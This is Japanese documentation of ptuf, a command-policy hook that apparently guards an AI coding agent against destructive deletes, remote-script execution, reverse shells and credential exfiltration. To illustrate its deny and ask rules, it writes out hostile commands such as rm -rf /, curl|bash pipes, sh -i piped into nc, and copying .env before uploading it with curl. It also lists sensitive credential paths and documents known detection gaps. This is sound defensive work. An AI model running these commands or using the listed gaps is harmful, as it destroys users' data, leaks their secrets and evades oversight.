# Policy Packs

ptuf は built-in pack を持つ。pack は config の `packs.<name>.enabled` で
まとめて ON/OFF できる。

| Pack | 既定 | 内容 |
| --- | --- | --- |
| `core.filesystem` | enabled | 破壊的 `rm` |
| `core.network` | enabled | remote script pipe |
| `core.secrets` | enabled | 機密 path の読取 / 外部送信 |
| `core.git` | enabled | 危険な git 操作と bypass |
| `core.self_protection` | enabled | ptuf 自身と hook 設定の保護 |
| `core.engine` | enabled | 動的コード評価 (`bash -c` / `eval` 等) の確認 |
| `core.injection` | enabled | 読み込むファイル中身の不可視文字インジェクション検査 |
| `core.project_hygiene` | disabled | lockfile / protected branch 規約 |
| `core.workspace` | disabled | workspace 外への Read/Write/redirect/MCP path/Bash のファイル引数 |

## `core.filesystem`

| Rule id | Decision | hardDeny | severity |
| --- | --- | --- | --- |
| `core.filesystem.destructive-rm` | deny / ask | true | critical |
| `core.filesystem.rm-unknown-target` | ask | false | high |
| `core.filesystem.rm-unknown-directory` | ask | false | high |

現在は `rm -rf /`, `rm -rf ~`, repo root や親 directory への危険な再帰削除を
主対象にする。`-f` は条件にしない (`rm -r ~` も deny): `rm` が自分から確認するのは
標準入力が端末のときだけで、hook 経由の実行では確認なしに消えるため。`-i` / `-I` /
`--interactive` で確認を求めている場合は、`-f` がなければ発火しない (`yes | rm -ri ~`
のように応答を流し込む形は既知の取り逃し)。比較前に rm ターゲット token を軽量正規化する — 先頭の連続
スラッシュを畳み込み (`//etc` → `/etc`)、末尾 `/` を除去する。`..` は次のように読む。

- `build..old` のように名前の一部なら、普通の名前として扱う。`$X..` や `..*` のように展開後に
  `..` になりうるものは deny のまま。
- `/` と `~` / `$HOME` から始まるパスでは、文字列として畳んでから判定する (`~/p/../q` → `~/q`)。
  起点を超えるもの (`~/../x`)、`..` より前に glob や変数があるもの、抜けるディレクトリが
  シンボリックリンクのもの (調べられない場合を含む) は、行き先が文字列と変わりうるので deny にする。
  同じ行に `ln` や `HOME` への代入があるとき、`ssh` / `su -c` / `bash -c` などが運ぶコードの中、
  Windows の `/` から始まるパスも、ptuf が見るディスクやホームと食い違いうるので畳まない。
- それ以外 (`../x`、`./a/../b`、`~alice/a/../b`) は、どこを指すか読めないので deny にする。

絶対パスで第1パスセグメントに glob メタ (`*`, `?`, `[`) を含むターゲットも
同様に悲観 deny する (`/e*` → `/etc` 展開しうる)。macOS で `/etc` などの実体がある
`/private` の直下も第1セグメントと同じに扱う。第2セグメント以降の glob
(`/tmp/*` 等) は既存の system-root 前置判定に委ね allow を維持する。例外は、
ホームや共有ルートの直下をすべて選ぶ glob (`*`、`.*`、`[!.]*`、`*/*` のように、
名前を絞る文字がないもの):

- `~/*`、`/home/alice/*`、`/Users/alice/*` は deny。`~` の直下だけは、`~/????` や `~/[0-9]*` の
  ように glob 以外の文字がないものと、展開後にそうなりうるもの (`~/*$X`、`~/{a,b}*`) も deny
- `/mnt/*`、`/srv/*`、`/Volumes/*`、`/private/var/*` など、ルート自体だけを保護する場所は
  ask。中身の削除は日常的な操作でもあるが、`hardDeny` の deny は allowlist でも
  外せないため、その場で許可できる ask に留める

`~/foo*`、`~/*/node_modules`、`/home/alice/foo*`、`/mnt/scratch/build` は allow。

Windows のドライブ (`C:/`、`'C:\'`) とその直下の `Windows` / `Program Files` / `ProgramData` / `Users`、
`Users` の下の各ユーザ、それらを指す変数 (`$USERPROFILE`、`$SYSTEMDRIVE` など) も同じ扱いにする。この綴りは Unix に現れないので OS を問わない。
`/c` をドライブと読むのは Windows だけ。`cd /c/Windows && rm -rf *` のように、移動した先のドライブでも同じ。

行に書かれた `--` の後ろの `-r` と、引用符の中の `~` はファイル名として読む (`rm -- -r /usr`、
`rm -rf '~'` は allow)。語を取り出した後では区別できないので、lexer が `./-r`、`./~` と綴り直す。
対象はコマンドの先頭にある `rm` だけで、`sudo rm` や、もう一度展開される `eval rm -rf '~'` は
綴り直さず deny のままにする。

`sudo rm -rf /` や
`doas -u root rm -rf /etc`、`env rm -rf /`、`command rm -rf /` のような
プレフィックスラッパー (権限昇格系 `sudo` / `doas` / `pkexec` / `run0`、および
POSIX コマンドラッパー `env` / `command`) 経由も `unwrap_all_prefix_wrappers` で
全層剥がして評価し (`sudo env rm ...` のような入れ子も inner head まで到達。
value-taking option も skip する。`env FOO=bar rm ...` の
inline `KEY=VALUE` 代入も跨ぐ)、`su -c '...'` の内側コードは再 parse して
`inner_argv` 経由で同じ rule に流す。

`find PATH … -delete` と `find PATH … -exec CMD` は、`PATH` が上の危険なターゲットで、
削除に届くまでの条件がツリーをほとんど絞らないときに `rm -rf PATH` と同じに扱う。
`CMD` は `rm` (`-i` などで確認を求める形を除く) / `unlink` / `shred` と、`{}` を移動元に
取る `mv`。`find PATH … | xargs CMD` は
`find PATH … -exec CMD {} +` として判定する。条件は次のように読む。

- 左から評価し、削除より前にある条件だけを見る。`-o` の右は、左が必ず真なら実行されない。
- 絞らない条件: `-type` / `-prune` / `-readable` など、必ず真になる条件 (`-name '*'`、
  始点と同じ綴りで始まる `-path '/usr/*'`、`-regex '.*'`、`-size +0`、2000 年より前の
  `-newermt`)、除外だけの条件 (`! -name x`、`! -empty`)。
- 絞る条件: それ以外の条件。時刻とサイズの比較は、否定しても範囲の指定なので絞るとみなす
  (`! -newer x`)。
- 知らない条件と、必ず真だと読み取れない値 (`-newermt '50 years ago'`) は絞るとみなして
  allow にする。hardDeny なので、絞っている削除を誤って止めると回避手段がないため。
  知らない条件の否定は除外だけの条件として扱い、deny にする。

### 対象が別のコマンドの出力になる削除

`rm -rf $(…)`、`… | xargs rm -rf`、`… | parallel rm -rf`、`… | while read f; do rm -rf "$f"; done`
と、それを変数や `for` に入れた形は、対象を出力するコマンドを `src/facts/output.rs` が読む。
コマンドは実行しない。読んだ結果は 3 つに分かれる。

- 出力が分かる (`echo` / `printf` / ヒアドキュメント / `ls -d` / `dirname` / `realpath` /
  絞らない `find` と、それを `sort` / `head` / `grep` などに通したもの): 対象を直接書いたときと
  同じに判定する。`rm -rf $(echo /usr)` と `ls -d /* | xargs rm -rf` は deny。
- 保護対象にはならない名前だと分かる (`mktemp`、条件付きの `find`、`-d` のない `ls`、
  `git ls-files`、`date` など): allow。ただし `/` や `~` の直下につなぐ形
  (`ls / | xargs -I{} rm -rf /{}`) は ask。
- それ以外 (`cat list`、`sed`、`awk`、自作スクリプト、知らないコマンド): 出力が対象の先頭に来るなら
  `core.filesystem.rm-unknown-target` が ask を返す。`build/$(cat name)` のように、前に書かれた
  部分で場所が決まる形は allow。

同じ rule は、値の分からない変数が空だと `/` やその直下の全部が消える形 (`rm -rf "$DIR"/*`、
`rm -rf /"$X"`) にも ask を返す。`${DIR:?}` と書けば、空のときに `rm` が動かないので発火しない。
`rm -rf "$DIR"` と `rm -rf "$DIR/build"` は日常の形なので allow のまま。

`destructive-rm` は hardDeny で allowlist を使えないので、rule を分けてある。

`..` から始まる場所を絶対パスにする `$(cd ../.. && pwd)` だけは、`..` でも作業ディレクトリから
解決し、`cd ../.. && rm -rf build` と同じ基準で判定する (`X="$(cd ../.. && pwd)"; rm -rf "$X/build"`
は allow)。次のどれかに当たれば、ほかの `..` と同じく deny のまま:

- 消すのが、求めた場所そのもの、その直下の glob (`"$X"/*`)、作業ディレクトリ・
  リポジトリ・`additionalWorkspaces`・ホームを含むディレクトリ (symlink の先も見る)。
- 値の分からない部分がある (`"$X/build/$V"`)。
- 名前に `.` で始まる部分がある (`"$X/.git"`) か、システムディレクトリと同じ (`"$X/lib"`)。
  後者は、`cd` が失敗して `$X` が空になると `/lib` を指すため。
- 求めた場所が `/` か、存在しないか、空白や glob の文字を含む。
- 置換が `cd DIR && pwd` だけでできていない、`DIR` が `.` / `..` 以外で始まる、置換の入れ子の中にある。
- 起点が分からない: 置換の外で `cd` / `source` / `eval` などを使う行、`pwd` などを定義し直す行、
  `bash -c` や `su -c` の中、tool の入力に `workdir` などがある場合、PowerShell。

既知の取り逃し: `realpath` / `readlink -f` の引数が保護対象への symlink である場合、`mapfile` や
`read -a` で配列に読む形、`parallel -a FILE` / `:::: FILE`、`read` より前の行で変えた `IFS`、
保護対象へ移った後の `ls` が出す相対名 (`cd /usr && ls | xargs rm -rf`)。
条件で絞っていても、残るのが危険なターゲットなら deny にする (`src/rules/find_loss.rs`)。
始点の下にある次のディレクトリごとに、条件がその中身をほとんど通すか
(`find / -path '/usr/*' -delete`)、ディレクトリ自体を通して `rm -r` か `mv` に渡すか
(`find / -name usr -exec rm -rf {} +`) を見る。

- 調べるのは、system root と共有ルート、`/usr/lib` などその主要な部分、`-path` / `-regex` の
  ワイルドカードより前が名指しする場所。最後の `/*` より前にまだワイルドカードがあれば、
  名指しとはみなさない (`-path '/usr/*/__pycache__/*'`)。
- 末尾が絞られていれば allow (`-path '/usr/share/foo/*.tmp'`)。`-name` で選ぶ場合も、
  system root の下の普通の名前は allow (`find /usr -name __pycache__ -exec rm -rf {} +`)。
- `-maxdepth` / `-mindepth` で届かないディレクトリは除く。
- 始点が読めない場合 (`find "$X" …`) は、条件が名指しする場所だけを調べる。

始点とオプションは、式のどこにあっても読む (`find -depth / -delete`、`find / -x -delete`)。
GNU `find` ではエラーになるが、`bfs` は受け付け、Claude Code の Bash では `find` が `bfs` を呼ぶ。

既知の取り逃し: 利用者のホームを名前だけで選ぶ形 (`find /home -name alice -exec rm -rf {} +`)、
`cd /` の後に相対の始点から選ぶ形のうち、`-path './usr/*'` のように綴らないもの
(`cd / && find . -name usr -exec rm -rf {} +`)。

### 作業ディレクトリの追跡

相対パスの対象は、同じ行の中で移った先と結合してから判定する (`cd /usr && rm -rf lib`)。
追跡は `src/facts/workdir.rs` にあり、self-protection と共有する。

- 読むのは `cd` / `pushd` / `popd` と、`env -C` / `sudo -D` / `unshare --wd` /
  `systemd-run --working-directory` など wrapper のオプション。`( … )`、パイプ、`&`、
  `bash -c` の中での移動は外に影響しない。
- 移動先は 1 つに決まらないことがある。`cd a || cd b`、`if`、存在しない
  ディレクトリへの `cd` (失敗しうる) では、ありうる場所をすべて調べ、1 つでも危険なら
  止める。存在するディレクトリへの `cd` の失敗は、`||` と `else` の側でだけ考える。
  同時に追うのは 8 か所、深さは 64 まで、`pushd` は 8 段までで、超えたら「読めない」とする。
- 移動先がリポジトリ (なければ hook の作業ディレクトリ) か `additionalWorkspaces` の中なら、
  移動していないときと同じに扱う。`/root/app` や `/opt/app` にあるプロジェクトで
  `cd /opt/app && rm -rf build` を止めないため。リポジトリが `/` や `$HOME`、
  system root そのものの場合は、この扱いをしない。
- 移動先が実行時まで決まらない場合 (`cd "$DIR" && rm -rf lib`、対応する `pushd` のない
  `cd -`) は、`core.filesystem.rm-unknown-directory` が Ask を返す。`destructive-rm` は
  hardDeny で allowlist を使えないので、rule を分けてある。
  `cd "$(git rev-parse --show-toplevel)"` と `cd "$(mktemp -d)"` は読める形として扱う。

既知の取り逃し: 行をまたいだ移動 (前の呼び出しで `cd` した先での `rm -rf lib`)、
`source` したファイルの中での移動、ループの 2 周目で効く移動、
symlink の先が保護対象のディレクトリ (`cd link && rm -rf lib`、`rm -rf ~/link/lib`)、同じ行で
`ln` 以外 (`tar x` など) が作るリンクを `..` で抜ける形、ログインシェルの開始位置
(`su - root -c 'rm -rf *'`)、同じ行で先に消したディレクトリへの `cd` の失敗。

### `rm` / `find` 以外で失う形

同じ結果になる次のコマンドも `destructive-rm` が判定する。読み取りは `src/rules/tree_loss.rs`
(`fd` は `src/facts/fd.rs`) にある。

| コマンド | 対象 | 範囲 |
| --- | --- | --- |
| `mv` | 移動元 | 丸ごと |
| `rsync --delete*` / `--del` | 宛先。source が中身を指すとき (`src/` / `.` / `host:` / `"$SRC"`) だけ | 丸ごと |
| `rsync --remove-source-files` | source | 丸ごと |
| `tar --remove-files` | archive に入れる path (`-C` と結合する) | 丸ごと |
| `trash` / `trash-put` / `gio trash` | 引数 | 丸ごと |
| `rimraf` (`npx` / `bunx` / `pnpm dlx` などの経由も) | 引数 | `rm -rf` と同じ |
| `fd … -x CMD` / `-X CMD`、`fd … \| xargs CMD` | 探索の始点。`CMD` は `find -exec` と同じ | `find` と同じ |

- 「丸ごと」は、`/`、system root、`/mnt` などの共有ルート、各ユーザのホームそのものと、
  その直下をすべて選ぶ glob (`~/*`、`/usr/*`) だけを指す。`mv /etc/x.conf /tmp` や
  `rsync --delete site/ /var/www/html/` は日常の操作で、`hardDeny` では許可する手段がないため
  allow のままにする。`/mnt/*` などは `rm` と同じく ask。
- 「丸ごと」の判定では `..` を文字列として畳む (`/usr/local/../../etc` → `/etc`)。起点の分からない
  相対パス (`mv ../a .`) は allow。移動先の分からない `cd "$DIR"` の後も、
  `rm-unknown-directory` が ask にするのは `rimraf` と `fd` だけ。
- `rsync` は、`-n` / `--dry-run` / `--list-only` / `--files-from` と、残りをすべて除外する filter
  (`--include='.vim/***' --exclude='*'`) があれば対象外。`--exclude=x` のような除外だけの指定や、
  ファイルから読む filter は絞っているとみなさない。
- `fd` は、pattern が `.` や `(.*)` のようにどの名前にも一致し、`-e` / `-S` / `--changed-*` / `-t x`
  のような絞る指定がないときだけ対象にする。`-S +0` や `--changed-within 100years` は絞っていない。

既知の取り逃し: 1 ファイルだけを消す形 (`unlink /usr/bin/env`、`rm -f /etc/passwd` と同じ扱い)、
system root の一部を `mv` や `rsync --delete` で失う形 (`mv /usr/lib /tmp/x`)、
リモート側を消す `rsync` (`rsync --delete x/ host:/usr/`)。

## `core.network`

| Rule id | Decision | hardDeny | severity |
| --- | --- | --- | --- |
| `core.network.remote-script-pipe` | deny | true | critical |
| `core.network.remote-code-exec` | deny | true | critical |
| `core.network.reverse-shell` | deny | true | critical |
| `core.network.download-then-exec` | ask | false | high |

`core.network.download-then-exec` は、ダウンロードしたものを同じ Bash 呼び出しの中で実行する場合に
Ask を返す (`curl -o i.sh URL && sh i.sh`、`curl URL | tar xz; ./install.sh`)。実装は
`src/rules/fetched_files.rs`。行を shell と同じ順に、`cd` も含めて読み (`src/facts/workdir.rs`)、
ダウンロードした中身を持ちうる名前を覚えていく。

覚える名前:

- fetcher の保存先。読み方は `core.self_protection` と同じ (「ダウンローダの保存先」の段落)。
  `git clone` / `scp` / `rsync` / `aws s3 cp` / `gh release download` などの取得先も含む
- 取得した中身、または覚えたファイルを読む pipeline の `>` / `>>` / `&>` 先と、`tee` / `dd of=` / `-o FILE` の書き込み先。
  `{ …; } > FILE`、`$(curl …)` を入れた変数、`tee >(…)` を経るものも同じ
- 覚えたファイルの `cp` / `mv` / `install` / `rsync` 先、`gunzip x.gz` の `x`、`gcc x.c` の `a.out`。
  `ln` は、どちらの名前で書いても読んでも同じファイルとみなす
- `tar` / `unzip` / `7z` などで展開した先と clone。中の名前は分からないので、そのディレクトリ以下の全部

実行とみなすもの:

- パスで起動する head (`./x`)、interpreter・`source`・`awk -f`・`make -f`・`java -jar` などのプログラム、
  その前のオプションの値 (`node -r ./x.js`)、`python3 -m x` の `x.py`、`BASH_ENV` / `LD_PRELOAD` などの値
- 標準入力から読むプログラム (`bash < x`、`exec < x; bash`、`cat x | python3`)
- `find … -exec bash {} \;`、`ls … | xargs bash` が渡すファイル。`find` の条件は `-name` / `-iname` だけを読み、
  ほかは満たすとみなす
- 名前だけで起動するプログラム。`bin` / `sbin` か、行の中で `PATH` に足したディレクトリに同名のファイルを置いたとき。
  `/usr/local` や `/usr/local/bin` などに展開したときは中の名前が分からないので、`ls` や `chmod` のような
  ファイル操作を除く全部
- パッケージの導入 (`dpkg -i x.deb`、`apt install ./x.deb`、`pip install x.whl`、`pip install -r r.txt`)

どのコマンドも成功し、覚えた名前は消えないとみなす。`curl -o x URL; echo ok > x; bash x` も Ask になる
(安全側)。関数・`trap`・loop の中身は後から動きうるので、行を 2 回読む。この読み方に見逃しがないことは
`formal/tla/FetchRun.tla` で検査している。

次の形は Ask にしない。

- 展開や clone をしたディレクトリでの `make`、`npm install`、`pip install .`。普段の作業と区別できないため。
  ダウンロードした `Makefile` そのものを使う `make` は Ask
- clone や展開先での `python3 -m pytest` のような決まった道具 (`PYTHON_TOOLS`)。ほかの `-m NAME` は、
  その中の `NAME.py` を実行しうるので Ask
- データとして渡すだけの形 (`python3 x.py data.json`、`python3 x.py < data.json`)
- サーバが名前を決める保存先 (「ダウンローダの保存先」の段落)
- 中身を見て別のファイルを書き換えるもの (`git apply x.patch`) と、`docker compose -f x.yml`

同じ rule は、取得と実行が 1 つになった次の形にも Ask を返す。

- URL を直接実行する: `deno run` / `bun run` / `npx` / `pnpm dlx` / `uv run` / `uvx --from` / `pipx run` の
  プログラム名、`pip` / `npm` / `cargo` / `dnf` / `rpm` などの install 対象が URL のとき。名前だけの
  `npx eslint` や `pip install requests` は対象外。実行するプログラムより後ろの引数
  (`npx playwright open https://…`) と、`--registry URL` のような接続先の指定も数えない
- コードの中で URL を読む: `pwsh -c "iwr URL | iex"`、`Rscript -e 'source("http…")'`、
  `php -r 'include "http…"'` など
- 取得した内容を別のマシンやコンテナのシェルに渡す: `curl … | ssh h bash`、`| docker exec -i c sh`。
  動くのが手元ではないので Deny にはしない

`core.network.remote-script-pipe` は、取得側と実行側の名前の一覧だけで判定する。例:

- `curl ... | bash`
- `wget -qO- ... | sh`
- `bash <(curl ...)` / `bash -c "$(curl ...)"` (process / command subst →
  `subst_argv`; ADR 0003 C / 0008)

`... | sudo bash` や `... | doas -u root bash`、`... | env bash`、
`env curl ... | sh` のようなプレフィックスラッパー (`sudo` / `doas` / `pkexec` /
`run0` / `env` / `command`) 経由の fetcher / interpreter も
`unwrap_all_prefix_wrappers` で全層剥がして判定する (value-taking option も
skip する)。fetcher / interpreter の
head は `head_basename` で basename 化するため `/usr/bin/curl ... | /bin/bash` の
ようなフルパス head も拾う。subst 再帰は fresh `seen_from` なので
`echo <(curl) | bash` は発火しない。

`core.network.remote-code-exec` は、名前だけでは決まらない形を扱う。plugin DSL では書けないので
`src/rules/remote_code.rs` にある。実行側がプログラムを**どこから読むか** (標準入力、script の引数、
`-c` の値) を調べ、そこに取得した内容が届くときだけ発火する。そのため
`gh api … | python3 -c '…'` や `… | python3 -m json.tool` のようにデータとして読む形は対象外。

- 取得側: 上の一覧に加えて `gh api`、`glab api`、`ssh`、`aws s3 cp`、`gsutil cat`、`kubectl get`、`rsync` など
- 実行側: 上の一覧に加えて `rbash`、`nodejs`、`irb`、`guile` など、引数で決まる `awk -f -` /
  `make -f -` / `tcc -run -`、コマンドのない `sudo -s` / `su -`
- 渡し方: pipe、`<( )`、`$( )`、変数 (`V=$(curl …); python3 <<< "$V"`)、`exec 3< <(curl …); bash <&3`、`mkfifo`

`remote-script-pipe` が発火するコマンドでは黙る (報告を 1 つにするため)。

`core.network.reverse-shell` は、シェルの入出力がネットワークにつながる形を Deny する:
`nc` / `ncat` の `-e` / `-c` / `--sh-exec` の値がシェル、`socat` の `EXEC:` / `SYSTEM:` がシェルで相手が
TCP などのとき、標準入力を実行するシェルの redirect 先が `/dev/tcp/…`、
`cat f | sh -i | nc h 80 > f`。`-e` / `-c` は版によって別の意味 (TLS、改行) なので、値がシェルの
ときだけ数える。`bash x.sh > /dev/tcp/h/80` は出力を送るだけなので対象外。

## `core.secrets`

| Rule id | Decision | hardDeny | severity | 対象 |
| --- | --- | --- | --- | --- |
| `core.secrets.sensitive-path-to-network` | deny | true | critical | 同一 pipeline (segment) 上で機密 path 参照と network sink (`curl`/`wget`/`nc`/`ncat`/`socat`/`telnet`/`scp`/`rsync`/`ftp`/`sftp`、および bash の `/dev/(tcp\|udp)/` への書き込み redirect) が共存。pipeline の redirect 先が機密 path の場合も対象。機密ファイルを同じコマンドの中で複製し、複製先を送信する形 (`cp .env x; curl -T x h`) も対象。アップロード CLI はサブコマンド付きで sink 扱い (`aws s3 cp/mv/sync`、`aws s3api put-object`、`gsutil cp/mv/rsync`、`gcloud storage cp/mv/rsync`、`az storage blob upload[-batch]`、`gh gist create/edit`、`gh release upload/create`、`rclone copy/copyto/move/moveto/sync/rcat`、`mc cp/mv/mirror/pipe`、`s3cmd put/sync`)。`ssh` は `ssh -i ~/.ssh/id_rsa host` 等の正当用途で偽陽性が多いため引数側では sink に含めず、同一 pipeline の上流コマンドが機密 path を参照する場合と、stdin redirect が機密 path の場合だけ sink として扱う |
| `core.secrets.sensitive-read` | deny | true | high | `Read` / `Edit` / `Write` / `MultiEdit` / `NotebookEdit` (`notebook_path`) / `Grep` (`path` と、対象を絞る glob) / `apply_patch`、または path を持つ MCP tool で機密 path を直接対象にする。書き込み本文 (`Write` content / `Edit` `new_string` / `MultiEdit` `edits[].new_string` / `NotebookEdit` `new_source` / MCP `content` / `apply_patch` added 行) は実データ shape (PEM blob) のみ対象で、`~/.aws/credentials` 等の path 言及 (手順書の記載など) では発火しない |
| `core.secrets.sensitive-bash-read` | ask | false | high | Bash の `<` redirect が機密 path を読む、または機密 path を引数に取るコマンドが「中身を出さない」と分かっているもの (`ls`/`chmod`/`git add` 等) 以外 |
| `core.secrets.sensitive-link` | ask | false | high | `ln` / `link` / `cp` / `mv` / `install` のリンク元・コピー元が機密 path |
| `core.secrets.secret-output-to-network` | deny | true | critical | 秘密を表示するコマンド (`env` / `gh auth token` / `aws configure get aws_secret_access_key` など) の出力を、リクエストの本文・URL・`/dev/tcp`・`ssh` や `nc` の標準入力として送る |
| `core.secrets.secret-output` | ask | false | high | 同じコマンドの出力を、画面・ファイル・別のコマンド・リクエストの認証欄に渡す |

機密分類は `~/.ssh/**`, `~/.aws/**`, `~/.config/gcloud/**`, `~/.kube/config`,
`~/.docker/config.json`, SSH 秘密鍵 `id_{rsa,dsa,ecdsa,ed25519}`, `.env*` /
`.envrc`, `.npmrc`, `.pypirc`, `*.tfstate`, `.netrc` / `_netrc`,
`.git-credentials` / `~/.config/git/credentials`, `~/.password-store/**`,
`~/.gnupg/**`, `~/.config/gh/hosts.yml`, `~/.azure/**`, `.vault-token`,
`*.key` / `*.p12` / `*.pfx` / `*.pem`, PEM blob など。`*.pem` は公開の証明書も含む。
`prod.pem` のような秘密鍵を名前では見分けられないため、分けない (#544)。
各ツールが自分のログイン情報を書くファイルは、まとめて 1 つの kind
`tool_credentials` に分類する: Claude Code (`.credentials.json`)、Codex
(`~/.codex/auth.json`)、`.pgpass`、`~/.cargo/credentials[.toml]`、
`~/.terraform.d/credentials.tfrc.json`、1Password CLI (`~/.config/op/config` /
`~/.op/config`)、helm (`~/.config/helm/registry/config.json`)、netlify
(`~/.config/netlify/config.json`)、stripe (`~/.config/stripe/config.toml`)、fly
(`~/.fly/config.yml`)、doppler (`~/.doppler/.doppler.yaml`)、vercel
(`com.vercel.cli/auth.json`)。helm と netlify は macOS の `~/Library/Preferences/`
側も見る。足すのは認証情報を持つファイルだけで、同じディレクトリの設定
(`~/.codex/config.toml` など) は対象にしない。トークンを `.netrc` に置く heroku の
`~/.config/heroku/config.json` と、パスワードが公知の `~/.android/debug.keystore` も
対象にしない。
`sensitive-path-to-network` は、認証に使うだけで送らない指定を数えない
(`src/rules/auth_args.rs`、#478): curl の `--cacert` / `--cert` (`-E`) / `--key` /
`--netrc-file` など、wget の `--ca-certificate` / `--private-key` など、
`CURL_CA_BUNDLE` / `SSL_CERT_FILE` / `SSL_CERT_DIR`、`scp` / `sftp` / `ssh` の `-i` と
`-o IdentityFile=` / `-o CertificateFile=`、`rsync -e 'ssh -i …'`。curl / wget の
`http(s)://` URL に含まれる名前も、手元のファイルではないので数えない。同じコマンドの
別の場所 (`-T key.pem`、コピー元、保存先 `-o ca.pem`) に機密 path があれば deny のまま。
読み切れない形は数える側に倒す: ssh 系は OpenSSH の `getopt` と同じく最初の operand で
option を終え (`scp a -i key.pem h:` は鍵のコピー)、別の option の値になった `-i`
(`scp -o -i key.pem h:`) や、引用符、glob、空白、置換を含む指定は
除外しない (`scp -i *.pem h:` は 2 本目以降の鍵をコピーする)。
機密 path の分類器は `src/facts/sensitive.rs` の `PROBES` 1 系統のみ。
Bash 系ルールは yes/no を返す `sensitive::matches` (`src/rules/patterns.rs` の
`matches_sensitive_path` が委譲)、ファイルツール / MCP 系は typed な
`classify` を使うが、どちらも同じ `PROBES` を引く。PEM blob の
header / footer パターンは `PEM_PRIVATE_KEY_{BEGIN,END}` として audit redactor
(`src/audit/redaction.rs`) とも共有する。
`.npmrc` / `.pypirc` / `.netrc` などの dotfile は `~/.npmrc` のようにパス境界
(`^` / `/` / 空白 / `=`・`@`・`<`・`:` / `~`・`$HOME`・`${HOME}` + `/`) に接する場合のみ機密とみなし、`data.npmrc`
のような lookalike は除外する。2 系統の一致は
`pbt_sensitive_path_matches_classify` property (`src/rules/patterns.rs`) と
engine レベルの `pbt_sensitive_path_parity_across_surfaces`
(`src/testing/engine_pbt.rs`) が恒久的に縛る。
`~` / `$HOME` 展開済みの絶対パス (`/home/user/.ssh/config`,
`/root/.aws/credentials` 等) も同一 regex で分類する (Claude Code の Read が
絶対 `file_path` を渡す bypass 対策)。
ファイルツール系分類器は 2 レーン構成: path / Bash token / URL には全 shape を
適用する `classify_into`、書き込み本文 (`Write` content / `Edit` `new_string` /
MCP `content` / `apply_patch` added 行) には data-bearing shape (`SensitiveKind::applies_to_content` =
`pem_blob` のみ) に絞った `classify_content_into` を使う。`apply_patch` は
`facts::patch::added_content` で `+` prefix 行のみ抽出し deletion/context 行は除外する。手順書等の散文が
機密 path に言及しただけでは `facts.sensitive` に載らず、plugin DSL の
`sensitive.pathKindAny:` にも content 由来の path kind は現れない。本文中の
path 言及を実行に移す時点では Bash 系ルール (`sensitive-bash-read` /
`sensitive-path-to-network`) が引き続き捕捉する。2 レーンの整合は
`pbt_classify_content_into_equals_filtered_classify`
(`src/facts/sensitive.rs`) が縛る。判定は case-insensitive で行うため
`.ENV` / `.Ssh` / `.AWS` 等の大文字混じりでも一致する (case-insensitive FS 上の
bypass 対策)。さらに機密 needle 英字の Unicode lookalike (キリル `е`→`e` 等) は照合前に
ASCII へ fold する (ADR 0007)。table 外の非 ASCII は素通し (正当な非 ASCII
ファイル名での FP を避ける)。`.env` 系の anchor には
`/`・空白に加えて glob meta (`*`, `?`, `[`, `]`) と `=` も含まれ、`cat *.env`、
`cp ?.env`、`dd if=.env`、`--env-file=.env` 等の literal token も検出する。

`sensitive-bash-read` は、機密名の一部を glob (`*` / `?` / `[…]`) にしたファイル引数と
`<` の対象も Ask する (`cat .e*`, `cat ~/.a*/cred*`, `cat ~/.docker/*`)。単語をパターンとして
既知の機密名と成分ごとに照合し、ディスクは見ない (`src/rules/sensitive_glob.rs`)。

- 名前の手がかりがない glob は対象外。先頭が `.` か、名前の文字を 2 つ以上含むことを条件に
  する。`cat *` / `cat src/*` は発火しない。拡張子で決まる鍵 (`*.key` 等) は、拡張子の文字を
  1 つ以上含む場合だけ対象にする (`*.k*` は Ask、`*.*` / `server.*` は対象外)。
- `grep` / `sed` / `awk` / `jq` / `yq` 系のパターン / プログラム (最初の位置引数か `-e` の値) と `tr` は
  見ない。parse 後の単語には quote の有無が残らず、`grep '.*' f` が glob に見えるため。
- `.git*` は `.git-credentials` に、`.*` は `.env` に一致しうるので、機密でないファイルしか
  ない場所でも Ask になる。
- `sensitive-path-to-network` (hardDeny) と `sensitive-link` の `ln` は glob を照合しない (`cp` / `mv` は照合する)。「一致しうる」
  だけで、解除できない Deny や dotfiles の `ln -s` を止めないため。
- `cd` を伴わない `..` を挟む綴り (`cat ~/.kube/x/../config`)、`dotglob` / `extglob` を有効にした glob は
  検出しない。

引数に機密 path を取るコマンドは、中身を出さないと分かっているもの以外すべて Ask する
(`src/rules/secret_args.rs`)。読むコマンドの一覧は完全にできない (#473 の時点で、ファイルを
読める 154 個のうち 119 個が Allow だった) ため、逆の一覧を持つ。

- 一覧は `SILENT_HEADS` のほか、`git` と `openssl` はサブコマンドごと。`git log` は patch を
  出さないと分かるオプションだけのとき、`git add` / `git commit` は `-p`・`-F`・
  `--pathspec-from-file` がないときだけ対象外にする。
- 設定として渡すだけのオプションも対象外にする: `docker` / `podman` / `node` の `--env-file`、
  `kubectl` / `helm` などの `--kubeconfig`、`ansible` の `--private-key`。ただし `config` や
  `env` など、その値を表示する単語が並ぶときは Ask する。コンテナの中のスクリプトが環境変数を
  表示する形は見えない。
- 空白を含む引数は、path の形で始まるもの以外は文章とみなす (`gh pr create --body "… .env …"`)。
- `rg` / `git grep` の検索パターンは、どの単語か確かなときだけ除く。
- `.env.example` / `.sample` / `.template` / `.dist` は、ここと `cp` / `mv` では機密とみなさない。
  `cat .env.example` は従来どおり Ask する。
- ネットワークへ送るコマンドは `sensitive-path-to-network` に任せる。

`sensitive-path-to-network` / `sensitive-bash-read` / `sensitive-link` は、コマンドが動く
ディレクトリからの相対名も見る (`cd ~/.aws && cat credentials`)。元の綴りで発火しなければ、
機密ファイルを指す語をディレクトリ込みの path に書き換えた command をもう一度判定する
(`src/rules/sensitive_cwd.rs`)。ディレクトリは `destructive-rm` と同じ `src/facts/workdir.rs`
が追い、hook の起動時の cwd も対象にする。

- `~/.aws` の中ではどの語も機密 path になるため、ファイルになりうる語だけを補う。`grep` の
  パターン、`curl` の URL、`scp h:key .` の保存先、`head -n 5` の数値は補わない。
- 移動先を読めない場合 (`cd "$DIR"`) は、`cd` などに渡した語をそのままつないで使う。`cd "$X/.aws"` の後は
  Ask、`cd "$DIR"; cat config.json` は発火しない。`cat "$DIR/config.json"` と同じ扱いで、
  Ask にすると普通の作業を止めすぎるため。
- `ls` / `find` / `fd` / `rg --files` / `git ls-files` が表示する名前は、受け取ったコマンドが読む・送るときだけ数える
  (`cd ~/.aws; ls | xargs cat` は Ask、`ls` だけなら発火しない)。
- `bash -c '…'` の中で移動し、複製してから送る形は Deny ではなく Ask になる。

